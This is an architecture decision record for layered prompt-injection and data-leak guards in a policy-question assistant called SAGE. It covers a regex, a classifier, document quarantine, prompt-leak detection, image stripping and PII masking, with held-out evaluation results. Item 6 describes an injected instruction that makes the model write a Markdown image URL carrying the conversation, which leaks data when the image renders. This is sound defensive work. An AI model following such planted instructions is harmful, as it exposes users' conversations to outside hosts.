# ADR 0003: Layered guards (B5)

Status: accepted, 2026-12-15. Numbers: [docs/results.md, B5](../results.md#b5-guardrails-featureguardrails).
Threat model: [docs/governance/threat_model.md](../governance/threat_model.md).

## Context

v1 had one input guard: 52 regular expressions, written together with the 37 attacks used to
test them. So its 100% block rate was measured on the same attacks it was written for. On
public attack sets it catches about 1 in 5. The Streamlit UI also refused any question
without a word from a fixed compliance vocabulary, and the API did not have this check.
Nothing looked at uploaded documents, at what the model sent back, or at the personal data
going into the logs that B2 added.

## Decisions

1. **Input guards run cheapest first, and the first hit wins:** regex, then classifier, then
   scope (`guards.check_input`). All three live in the pipeline, so the UI, the API and the
   evals apply the same rules.

2. **Classifier: `protectai/deberta-v3-base-prompt-injection-v2`, run locally on
   onnxruntime, pinned to a commit.** The alternative was Llama Prompt Guard 2 22M (the
   gravitee.io ONNX export, int8, 72 MB). The two were compared at threshold 0.5 before any
   other tuning:

   | | Gandalf | deepset injections | ObliQA questions wrongly blocked |
   |---|---|---|---|
   | ProtectAI v2 | 100% | 36.7% | 0 / 500 |
   | Prompt Guard 2 22M | 94.6% | 11.7% | 4 / 500 |

   ProtectAI may have seen Gandalf in training, so the deepset and CyberSecEval columns
   count for more. Its licence is Apache-2.0; Prompt Guard's is the Llama 4 licence. The
   costs: 739 MB fp32, and 5 to 30 ms per question on a laptop CPU. Int8 quantisation is
   left to B8, where the size and latency work belongs. The model's own threshold (0.5)
   is kept. Nothing was tuned on the evaluation sets.

3. **Scope is a short deny-list only.** It holds plainly general requests: jokes, essays,
   weather, "capital of". This is v1's own list, unchanged. v1's allow-list of compliance
   words was removed. It blocked 13.2% of real regulatory questions (ObliQA) and two
   TechNova eval questions. A lexical "does the corpus cover this" check was measured and
   rejected: it blocked 28% or more of legitimate TechNova questions. The deny-list blocks
   none of 575 legitimate questions and only 7% of general requests. The rest is handled at
   the output, where a structured answer with no verified quote is `not_covered` or
   withheld (ADR 0002).

4. **Documents: a regex hit is quarantined, a classifier hit is listed for review.** Every
   chunk is scanned at upload. The classifier gives near-certain scores (0.90 to 0.9999) to
   ordinary imperative policy text, such as "Credentials must NOT be shared under any
   circumstances" or "Shared logins are STRICTLY PROHIBITED". It flags 5 of the 99
   demo-corpus chunks, and those are exactly the Access Controls sections a user asks
   about. Raising the threshold doesn't separate them. Requiring a word that addresses an
   AI as well halved recall on inserted attacks (70% to 37%). Silently deleting a real
   policy section is the worse failure. So by default a classifier hit stays in the index
   and is shown to the uploader by section. `SAGE_SCAN_CLASSIFIER=quarantine` drops it
   instead, for deployments where uploads come from people other than the users. A regex
   hit (0 of 99 demo chunks, 0.2% of ObliQA passages) is always quarantined.

5. **System-prompt leakage is checked on the output with word shingles.** If an answer
   shares 3 or more 8-word passages with any prompt SAGE can send, it is withheld and
   replaced with SAGE's standard refusal. Two kinds of text are excluded first: the policy
   documents, and the sentences the prompts tell the model to say (taken from the quotes in
   the prompts, which can span two lines). The first version flagged 103 of 1,653 real
   answers, all of them the sanctioned "documents do not address this topic" sentence,
   because that quote spanned two lines. After the fix it flags none. Exact passages were
   chosen over embedding similarity: the prompts are mostly policy vocabulary, so a
   similarity score would fire on ordinary answers. A paraphrased leak gets through. The
   prompts hold no secrets, so that is accepted.

6. **Markdown images are removed from answers.** Streamlit and many API clients render
   Markdown, and an image loads on sight. A planted instruction could otherwise make the
   model write `![](https://host/?q=<conversation>)` and leak data without a click. SAGE's
   answers never need an image. Links are kept, because they need a click and policies
   cite URLs.

7. **Personal data is masked before it is stored or traced.** Microsoft Presidio with spaCy
   `en_core_web_md` at score 0.4 masks it in the query log (question, answer, error,
   feedback comment), the audit log and Langfuse (`mask=`). `en_core_web_sm` was measured
   too: it found 65.1% of spans against 70.5% for md, and changed 14 clean policy questions
   against md's 4. The prompt sent to the model is not masked: quotes must match the
   document word for word, and the user may be asking about the named person.
   `SAGE_PII_REDACTION=off` turns masking off.

8. **Measured on data the guards were not written against.** Every set is pinned to a
   commit: CyberSecEval prompt injection, Gandalf, deepset, Dolly general requests, ObliQA
   questions and passages, and synthetic PII documents. CyberSecEval states no licence, so
   it is downloaded at eval time and not committed. A promptfoo red team was generated
   locally with qwen2.5:7b and labelled by hand before anything was scored. The regex's own
   37 attacks are reported apart as in-sample. `make guards` reproduces every number.

## Consequences

- Held-out attacks blocked at input: 19.6% with the regex alone, 88.5% with all layers.
  Legitimate questions blocked: 0.0% with the regex alone, 0.9% with all layers.
- 5 of 20 hand-labelled legitimate promptfoo questions are blocked by the classifier, all
  of them questions about what the policies say about a named employee ("John Doe").
  Base64, rot13 and leetspeak versions of legitimate questions are blocked 65% of the time;
  real users don't write that way.
- One more answer-eval case is refused at input: ADV-008, by the classifier, and it
  expects a refusal. ADV-005, 009 and 010 were already refused by the regex. ADV-004
  ("What's the stock price of TechNova?") was refused only by the v1 UI's allow-list. It
  now goes to the model in every front end, and the B4 answer path answers it `not_covered`, risk N/A (both B4 structured runs).
- The image is larger by the classifier (739 MB) and spaCy md with spaCy (about 80 MB). The test suite
  turns both off by default, and tests use a fake classifier.
- API 1.3.0 adds `refused_reason`: `injection`, `off_topic`, `leak`, `no_context`,
  `no_evidence`, or null.
